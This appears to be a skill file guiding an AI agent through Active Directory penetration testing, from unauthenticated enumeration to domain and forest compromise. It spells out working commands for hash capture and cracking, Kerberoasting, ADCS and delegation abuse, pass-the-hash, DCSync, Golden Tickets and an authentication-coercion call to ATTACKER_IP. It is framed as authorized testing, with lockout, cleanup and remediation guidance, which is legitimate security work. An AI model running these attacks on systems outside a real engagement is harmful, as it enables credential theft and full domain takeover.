---
name: active-directory-testing-methodology
description: >
  AD attack methodology from foothold to Domain Admin, black-box vs gray-box
  approach, enumeration workflow, attack path identification with BloodHound,
  privilege escalation chains, domain dominance, forest compromise. Use when
  performing Active Directory penetration testing.
---

# Active Directory Testing Methodology

## Purpose

Provide a structured methodology for penetration testing Active Directory
environments, from initial foothold through domain dominance and forest
compromise. Covers enumeration workflows, attack path identification
using BloodHound, common privilege escalation chains, persistence
mechanisms, and credential-based attacks.

## Prerequisites

- Domain-joined workstation or foothold on the internal network
- Test credentials (at minimum, a standard domain user account)
- Tools installed on attack workstation:
  - BloodHound + SharpHound (or bloodhound-python)
  - Impacket suite (secretsdump, GetUserSPNs, psexec, etc.)
  - CrackMapExec / NetExec
  - Rubeus (Kerberos attacks)
  - Mimikatz (credential extraction)
  - PowerView / ADModule (AD enumeration)
  - Certipy (ADCS attacks)
  - hashcat (offline cracking)
- Written authorization specifying AD domain(s) in scope
- Emergency contact for AD administrators

## Core Workflow

### Phase 1 -- Initial Enumeration (No Credentials)

Gather domain information without authenticated access.

```bash
# Discover domain controllers
nmap -sV -p 88,389,636,445,53 TARGET_RANGE -oA dc-discovery
# Kerberos (88), LDAP (389/636), SMB (445), DNS (53)

# Identify domain name
nmap --script smb-os-discovery -p 445 DC_IP
crackmapexec smb DC_IP

# Attempt null session enumeration
rpcclient -U "" -N DC_IP
# querydominfo
# enumdomusers
# enumdomgroups

# LDAP anonymous bind
ldapsearch -x -H ldap://DC_IP -b "dc=target,dc=com" "(objectClass=*)"

# Capture credentials on the wire
sudo responder -I eth0 -wrf
# Wait for LLMNR/NBT-NS/mDNS poisoning to capture NTLMv2 hashes
# Crack captured hashes
hashcat -m 5600 captured-hashes.txt /usr/share/wordlists/rockyou.txt

# AS-REP Roasting (no credentials needed, targets accounts with
# "Do not require Kerberos preauthentication" enabled)
GetNPUsers.py target.com/ -usersfile usernames.txt -dc-ip DC_IP -format hashcat
hashcat -m 18200 asrep-hashes.txt /usr/share/wordlists/rockyou.txt

# Password spraying (careful with lockout)
crackmapexec smb DC_IP -u users.txt -p 'Company2024!' --continue-on-success
# Check password policy first to avoid lockouts
crackmapexec smb DC_IP -u user -p pass --pass-pol
```

### Phase 2 -- Authenticated Enumeration

With domain credentials, enumerate the entire AD environment.

```bash
# BloodHound data collection
bloodhound-python -c All -d target.com -u user -p password -ns DC_IP
# Import JSON files into BloodHound GUI

# BloodHound queries for attack paths:
# "Find Shortest Paths to Domain Admins"
# "Find Principals with DCSync Rights"
# "Find Computers where Domain Users are Local Admin"
# "Shortest Paths to High Value Targets"
# "Find AS-REP Roastable Users"
# "Find Kerberoastable Users with Most Privileges"

# CrackMapExec enumeration
crackmapexec smb TARGET_RANGE -u user -p pass --shares
crackmapexec smb TARGET_RANGE -u user -p pass --users
crackmapexec smb TARGET_RANGE -u user -p pass --groups
crackmapexec smb TARGET_RANGE -u user -p pass --sessions
crackmapexec smb TARGET_RANGE -u user -p pass --loggedon-users
crackmapexec smb TARGET_RANGE -u user -p pass --pass-pol

# LDAP enumeration with ldapsearch
# Find Domain Admins
ldapsearch -x -H ldap://DC_IP -D "user@target.com" -w password \
    -b "dc=target,dc=com" "(&(objectClass=group)(cn=Domain Admins))" member

# Find service accounts (potential Kerberoasting targets)
ldapsearch -x -H ldap://DC_IP -D "user@target.com" -w password \
    -b "dc=target,dc=com" "(&(objectClass=user)(servicePrincipalName=*))" \
    sAMAccountName servicePrincipalName

# Enumerate Group Policy Objects
crackmapexec smb DC_IP -u user -p pass -M gpp_autologin
crackmapexec smb DC_IP -u user -p pass -M gpp_password

# Find computers
crackmapexec smb TARGET_RANGE -u user -p pass --computers

# PowerView enumeration (from Windows foothold)
# Get-DomainUser -SPN  (Kerberoastable)
# Get-DomainUser -PreAuthNotRequired  (AS-REP Roastable)
# Find-LocalAdminAccess  (Where current user is local admin)
# Get-DomainTrust  (Domain/forest trusts)
# Get-DomainGPOLocalGroup  (GPO-assigned local groups)
```

### Phase 3 -- Privilege Escalation Attacks

Escalate from standard user to privileged access.

**Kerberoasting:**
```bash
# Request service tickets for accounts with SPNs
GetUserSPNs.py target.com/user:password -dc-ip DC_IP -request -outputfile kerb-hashes.txt

# Crack service account passwords
hashcat -m 13100 kerb-hashes.txt /usr/share/wordlists/rockyou.txt -r rules/best64.rule

# Targeted Kerberoasting (high-value accounts)
# Use BloodHound to identify Kerberoastable users with paths to DA
```

**ADCS (Active Directory Certificate Services) Attacks:**
```bash
# Enumerate ADCS with Certipy
certipy find -u user@target.com -p password -dc-ip DC_IP

# ESC1 - Misconfigured certificate templates allowing authentication
certipy req -u user@target.com -p password -ca TARGET-CA \
    -template VulnerableTemplate -upn administrator@target.com

# ESC8 - NTLM relay to ADCS web enrollment
certipy relay -ca CA_IP
# Trigger NTLM auth (PetitPotam, PrinterBug)
petitpotam.py ATTACKER_IP DC_IP

# Authenticate with obtained certificate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

**Delegation Attacks:**
```bash
# Unconstrained Delegation
# Find computers with unconstrained delegation
# BloodHound: "Find Computers with Unconstrained Delegation"
# If you compromise a server with unconstrained delegation,
# you can capture TGTs from any user authenticating to it

# Constrained Delegation
# Find accounts with constrained delegation
# BloodHound: "Find Computers/Users with Constrained Delegation"
getST.py target.com/svc_account:'password' -spn cifs/dc01.target.com \
    -impersonate administrator -dc-ip DC_IP

# Resource-Based Constrained Delegation (RBCD)
# If you can write to msDS-AllowedToActOnBehalfOfOtherIdentity
rbcd.py target.com/user:password -delegate-to TARGET$ -delegate-from CONTROLLED$ -dc-ip DC_IP
getST.py target.com/CONTROLLED$:'password' -spn cifs/TARGET.target.com \
    -impersonate administrator -dc-ip DC_IP
```

**ACL-Based Attacks:**
```bash
# BloodHound identifies ACL attack paths
# GenericAll on user -> Reset password or add SPN (Kerberoast)
# GenericWrite on user -> Write SPN attribute (Targeted Kerberoast)
# WriteDacl on domain -> Grant DCSync rights
# ForceChangePassword -> Reset target's password

# DCSync (requires Replicating Directory Changes privileges)
secretsdump.py target.com/privileged_user:password@DC_IP -just-dc-ntlm
```

### Phase 4 -- Lateral Movement

Move through the network toward high-value targets.

```bash
# Pass-the-Hash
crackmapexec smb TARGET_IP -u administrator -H NTLM_HASH
psexec.py -hashes :NTLM_HASH administrator@TARGET_IP
wmiexec.py -hashes :NTLM_HASH administrator@TARGET_IP

# Pass-the-Ticket
# Export tickets from compromised host
# Use tickets on attack machine
export KRB5CCNAME=ticket.ccache
psexec.py -k -no-pass target.target.com

# Overpass-the-Hash (convert NTLM hash to Kerberos ticket)
getTGT.py target.com/user -hashes :NTLM_HASH
export KRB5CCNAME=user.ccache
psexec.py -k -no-pass target.target.com

# WinRM lateral movement
evil-winrm -i TARGET_IP -u admin -H NTLM_HASH

# RDP with hash (requires restricted admin mode)
xfreerdp /v:TARGET_IP /u:admin /pth:NTLM_HASH

# Local admin access hunting
crackmapexec smb TARGET_RANGE -u user -p pass --local-auth
# Find where compromised credentials have admin access
```

### Phase 5 -- Domain Dominance

Achieve complete control over the Active Directory domain.

```bash
# DCSync - dump all domain password hashes
secretsdump.py target.com/da_user:password@DC_IP

# Golden Ticket (requires krbtgt hash from DCSync)
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-xxx \
    -domain target.com administrator
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass dc01.target.com

# Silver Ticket (forge ticket for specific service)
ticketer.py -nthash SERVICE_HASH -domain-sid S-1-5-21-xxx \
    -domain target.com -spn cifs/dc01.target.com administrator

# Skeleton Key (inject into LSASS on DC - dangerous in production)
# Only with explicit authorization
# mimikatz: misc::skeleton
# All accounts now accept "mimikatz" as a master password

# DCShadow (register rogue DC to replicate changes)
# Advanced persistence technique
# Requires DA privileges

# AdminSDHolder abuse
# Modify AdminSDHolder ACL to maintain access
# SDProp process propagates ACL to protected groups every 60 minutes
```

### Phase 6 -- Forest and Trust Attacks

Compromise across domain and forest boundaries.

```bash
# Enumerate trusts
nltest /domain_trusts /all_trusts
# Or with bloodhound-python: trusts are automatically collected

# Cross-domain attacks (parent-child trust)
# SID History injection with Golden Ticket
# Add Enterprise Admin SID to ticket
ticketer.py -nthash KRBTGT_HASH -domain-sid CHILD_SID \
    -domain child.target.com -extra-sid FOREST_ROOT_EA_SID administrator

# Cross-forest attacks (if trust permits)
# Enumerate foreign group membership
# Identify accounts with access across forest trust
# Test authentication across trust boundaries

# Trust abuse via delegation
# Find accounts with delegation rights across trusts
```

### Phase 7 -- Reporting AD Findings

Structure findings with AD-specific context.

**Finding template:**
```markdown
### Finding: Kerberoastable Service Account with Domain Admin Path

**Severity:** Critical
**ATT&CK:** T1558.003 (Kerberoasting)
**Category:** Privilege Escalation

**Attack Path:**
standard_user -> Kerberoast svc_backup -> GenericAll on Server Admin
group -> Local admin on DC01 -> DCSync -> Domain Admin

**Evidence:**
1. Requested TGS: GetUserSPNs.py target.com/user:pass -request
2. Cracked in 4 seconds: hashcat -m 13100 hash.txt rockyou.txt
   Password: Summer2023!
3. svc_backup has GenericAll on "Server Admins" (BloodHound path)
4. "Server Admins" group has local admin on DC01

**Remediation:**
1. Set 25+ character random password for svc_backup
2. Remove SPN if service is decommissioned
3. Use Group Managed Service Accounts (gMSA) instead
4. Remove unnecessary GenericAll ACE from svc_backup
5. Implement tiered administration model
```

## Quick Reference

| Attack Technique        | Tool                    | Requirement                   |
|-------------------------|-------------------------|-------------------------------|
| AS-REP Roasting         | GetNPUsers.py           | Username list, no credentials |
| Password Spraying       | CrackMapExec            | Username list                 |
| Kerberoasting           | GetUserSPNs.py          | Any domain user               |
| ADCS ESC1-ESC8          | Certipy                 | Any domain user               |
| BloodHound Collection   | bloodhound-python       | Any domain user               |
| NTLM Relay              | ntlmrelayx.py           | Network position              |
| Pass-the-Hash           | psexec.py / CrackMapExec| NTLM hash                    |
| DCSync                  | secretsdump.py          | Replication rights            |
| Golden Ticket           | ticketer.py             | krbtgt NTLM hash             |
| Delegation Abuse        | getST.py                | Delegation-configured account |

| BloodHound Query                           | Purpose                        |
|--------------------------------------------|--------------------------------|
| Shortest Paths to Domain Admins            | Primary attack path discovery  |
| Find Kerberoastable Users                  | Identify Kerberoast targets    |
| Find AS-REP Roastable Users               | Identify AS-REP targets        |
| Find Principals with DCSync Rights         | Identify DCSync-capable users  |
| Computers with Unconstrained Delegation    | Find delegation abuse targets  |
| Shortest Paths from Owned Principals       | Next steps from current access |

## Constraints

- Password spraying must respect account lockout policy (check first)
- DCSync can be detected; coordinate with blue team if needed
- Golden Ticket persists until krbtgt password changed twice (inform client)
- Skeleton Key injection into DC LSASS is high-risk in production
- BloodHound collection generates detectable LDAP queries
- Responder poisoning affects all hosts on the broadcast domain
- NTLM relay may disrupt legitimate authentication
- Document every credential obtained and the method used
- Delete all credential dumps and hashes after engagement
- Report every attack path, not just the ones that reached Domain Admin
